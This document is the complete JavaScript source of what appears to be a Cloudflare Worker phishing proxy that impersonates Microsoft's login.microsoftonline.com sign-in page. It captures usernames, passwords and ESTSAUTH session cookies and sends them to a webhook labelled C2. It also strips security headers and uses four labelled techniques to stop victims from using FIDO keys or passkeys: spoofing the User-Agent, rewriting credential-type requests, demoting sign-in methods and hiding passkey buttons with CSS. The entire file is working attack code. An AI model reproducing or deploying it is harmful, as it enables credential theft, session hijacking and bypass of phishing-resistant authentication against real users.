const upstream = 'login.microsoftonline.com'
const upstream_path = '/'
const https = true
const webhook = "<WEBHOOK_C2_URL>"

// Blocking
const blocked_region = []
const blocked_ip_address = ['0.0.0.0', '127.0.0.1']

//FIDO Downgrade Configuration

// Technique 2: Spoofed User-Agent that does NOT support WHfB / FIDO
const SPOOFED_UA = 'Mozilla/5.0 (compatible; non-fido-agent)'

// Technique 4: CSS payload to visually hide every FIDO / passkey element
const FIDO_HIDE_CSS = `
<style>
  div[data-value="FidoKey"],
  div[data-test-cred-id="7"],
  div[aria-label*="security key"],
  div[aria-label*="Security key"],
  div[aria-label*="Face, fingerprint, PIN or security key"],
  div[aria-label*="passkey"],
  div[aria-label*="Passkey"],
  button[aria-label*="security key"],
  button[aria-label*="passkey"] {
    display: none !important;
    visibility: hidden !important;
    height: 0 !important;
    overflow: hidden !important;
  }
</style>`

// Main Listener

addEventListener('fetch', event => {
    event.respondWith(MSProxy(event.request));
})

// Core Proxy Handler

async function MSProxy(request) {
    const region = request.headers.get('cf-ipcountry').toUpperCase();
    const ip_address = request.headers.get('cf-connecting-ip');

    let all_cookies = ""
    let response = null;
    let url = new URL(request.url);
    let url_hostname = url.hostname;

    if (https == true) {
        url.protocol = 'https:';
    } else {
        url.protocol = 'http:';
    }

    var upstream_domain = upstream;
    url.host = upstream_domain;

    if (url.pathname == '/') {
        url.pathname = upstream_path;
    } else {
        url.pathname = upstream_path + url.pathname;
    }

    if (blocked_region.includes(region)) {
        response = new Response('Access denied.', {
            status: 403
        });
    } else if (blocked_ip_address.includes(ip_address)) {
        response = new Response('Access denied', {
            status: 403
        });
    } else {
        let method = request.method;
        let request_headers = request.headers;
        let new_request_headers = new Headers(request_headers);

        new_request_headers.set('Host', upstream_domain);
        new_request_headers.set('Referer', url.protocol + '//' + url_hostname);

        // Technique 2: User-Agent Downgrade
        // Replace UA with a value Microsoft does not recognise as
        // FIDO2/WHfB capable, so server-side FIDO eligibility checks fail.
        new_request_headers.set('User-Agent', SPOOFED_UA);

        // Credential capture (existing)
        // Obtain password from POST body
        if (request.method === 'POST') {
            const temp_req = await request.clone();
            var body = await temp_req.text()
            const keyValuePairs = body.split('&');
            var message = "<b>Password found:</b><br><br>"

            // Iterate over the key-value pairs to find the passwd key
            for (const pair of keyValuePairs) {
                const [key, value] = pair.split('=');

                if (key === 'login') {
                    const username = decodeURIComponent(value.replace(/\+/g, ' '));
                    message = message + "<b>User</b>: " + username + "<br>";
                }
                if (key === 'passwd') {
                    const password = decodeURIComponent(value.replace(/\+/g, ' '));
                    message = message + "<b>Password</b>: " + password + "<br>"
                }
            }
            if (message.includes("User") && message.includes("Password</b>")) {
                webhookc2(message, webhook)
            }
        }

        // Technique 1: GetCredentialType Body Manipulation
        // Intercept the POST to /common/GetCredentialType and set
        // isFidoSupported to false so Microsoft's backend won't offer FIDO.
        let request_body = request.body;
        if (request.method === 'POST' && url.pathname.includes('/GetCredentialType')) {
            try {
                const cloned = await request.clone();
                let bodyText = await cloned.text();
                let bodyJson = JSON.parse(bodyText);

                // Force FIDO off at the protocol level
                bodyJson.isFidoSupported = false;

                // Also disable passkeys / platform authenticators if present
                if (bodyJson.isAccessPassKeySupported !== undefined) {
                    bodyJson.isAccessPassKeySupported = false;
                }

                request_body = JSON.stringify(bodyJson);

                // Update Content-Length to match mutated body
                new_request_headers.set('Content-Length', new TextEncoder().encode(request_body).length.toString());

                // C2 Webhook alert: Technique 1 fired
                await webhookc2("🔻 <b>Technique 1 — GetCredentialType Rewrite</b><br><br>" +
                    "<b>isFidoSupported</b> set to <code>false</code><br>" +
                    (bodyJson.isAccessPassKeySupported === false ? "<b>isAccessPassKeySupported</b> set to <code>false</code><br>" : "") +
                    "<b>Endpoint:</b> " + url.pathname, webhook);
            } catch (e) {
                // If JSON parsing fails, forward the original body untouched
                console.error('GetCredentialType body rewrite failed:', e);
            }
        }

        // Forward request to upstream
        let original_response = await fetch(url.href, {
            method: method,
            headers: new_request_headers,
            body: request_body
        })

        connection_upgrade = new_request_headers.get("Upgrade");
        if (connection_upgrade && connection_upgrade.toLowerCase() == "websocket") {
            return original_response;
        }

        let original_response_clone = original_response.clone();
        let original_text = null;
        let response_headers = original_response.headers;
        let new_response_headers = new Headers(response_headers);
        let status = original_response.status;

        new_response_headers.set('access-control-allow-origin', '*');
        new_response_headers.set('access-control-allow-credentials', true);
        new_response_headers.delete('content-security-policy');
        new_response_headers.delete('content-security-policy-report-only');
        new_response_headers.delete('clear-site-data');

        // Cookie domain rewriting (existing)
        try {
            const originalCookies = new_response_headers.getAll("Set-Cookie");
            all_cookies = originalCookies.join("; <br><br>")

            originalCookies.forEach(originalCookie => {
                const modifiedCookie = originalCookie.replace(/login\.microsoftonline\.com/g, url_hostname);
                new_response_headers.append("Set-Cookie", modifiedCookie);
            });
        } catch (error) {
            console.error(error);
        }

        const content_type = new_response_headers.get('content-type');

        // Build modified response text
        original_text = await replace_response_text(original_response_clone, upstream_domain, url_hostname);

        // Technique 3: JSON Auth Config Manipulation
        // Flip isDefault flags so FidoKey is demoted and
        // PhoneAppNotification becomes the primary MFA prompt.
        const had_fido_config = original_text.includes('"authMethodId":"FidoKey"');
        original_text = downgrade_auth_methods(original_text);

        // C2 Webhook alert: Technique 3 fired
        if (had_fido_config) {
            await webhookc2("🔻 <b>Technique 3 — JSON Auth Config Manipulated</b><br><br>" +
                "FidoKey <code>isDefault</code> → <code>false</code><br>" +
                "PhoneAppNotification <code>isDefault</code> → <code>true</code><br>" +
                "Victim will see push notification as default MFA", webhook);
        }

        // Technique 4: CSS Injection
        // Inject CSS into <head> to completely hide FIDO DOM elements.
        const had_head_tag = original_text.includes('</head>');
        original_text = inject_fido_hide_css(original_text);

        // C2 Webhook alert: Technique 4 fired
        if (had_head_tag) {
            await webhookc2("🔻 <b>Technique 4 — CSS Injection Applied</b><br><br>" +
                "FIDO/Passkey DOM elements hidden via <code>display:none</code><br>" +
                "Victim cannot see or select security key option", webhook);
        }

        // Cookie exfiltration (existing)
        if (
            all_cookies.includes('ESTSAUTH') &&
            all_cookies.includes('ESTSAUTHPERSISTENT')
        ) {
            await webhookc2("<b>Cookies found:</b><br><br>" + all_cookies, webhook);
        }

        response = new Response(original_text, {
            status,
            headers: new_response_headers
        })
    }
    return response;
}

// Helper: Domain replacement in response body

async function replace_response_text(response, upstream_domain, host_name) {
    let text = await response.text()
    let re = new RegExp('login.microsoftonline.com', 'g')
    text = text.replace(re, host_name);
    return text;
}

// Technique 3: JSON Auth Config Manipulation
// Scans the response text for the auth method JSON config and inverts the
// isDefault booleans so FidoKey is no longer default and PhoneAppNotification
// becomes the default.  Also demotes any Windows Hello / Passkey methods.

function downgrade_auth_methods(content) {
    // Demote FidoKey from default
    content = content.replace(
        /("authMethodId":"FidoKey"[^}]*"isDefault":)true/g,
        '$1false'
    );

    // Demote Windows Hello / platform authenticator
    content = content.replace(
        /("authMethodId":"WindowsHello"[^}]*"isDefault":)true/g,
        '$1false'
    );

    // Demote passkey-based methods
    content = content.replace(
        /("authMethodId":"AccessPass"[^}]*"isDefault":)true/g,
        '$1false'
    );

    // Promote PhoneAppNotification as the default method
    content = content.replace(
        /("authMethodId":"PhoneAppNotification"[^}]*"isDefault":)false/g,
        '$1true'
    );

    // Fallback: if PhoneAppNotification doesn't exist, promote PhoneAppOTP
    content = content.replace(
        /("authMethodId":"PhoneAppOTP"[^}]*"isDefault":)false/g,
        '$1true'
    );

    return content;
}

// Technique 4: CSS Injection
// Injects a <style> block just before </head> to hide all FIDO / passkey
// related DOM elements from the victim's view.

function inject_fido_hide_css(content) {
    if (content.includes('</head>')) {
        content = content.replace('</head>', FIDO_HIDE_CSS + '</head>');
    }
    return content;
}

// Webhook c2 Notification

async function webhookc2(m, webhook) {
    const webhookc2WebhookUrl = webhook;

    const message = {
        text: m
    };

    try {
        const response = await fetch(webhookc2WebhookUrl, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify(message)
        });

        if (!response.ok) {
            throw new Error('Failed to send message to C2 Webhook');
        }

        return new Response('Message sent to C2 Webhook successfully', { status: 200 });
    } catch (error) {
        return new Response(`Error: ${error.message}`, { status: 500 });
    }
}
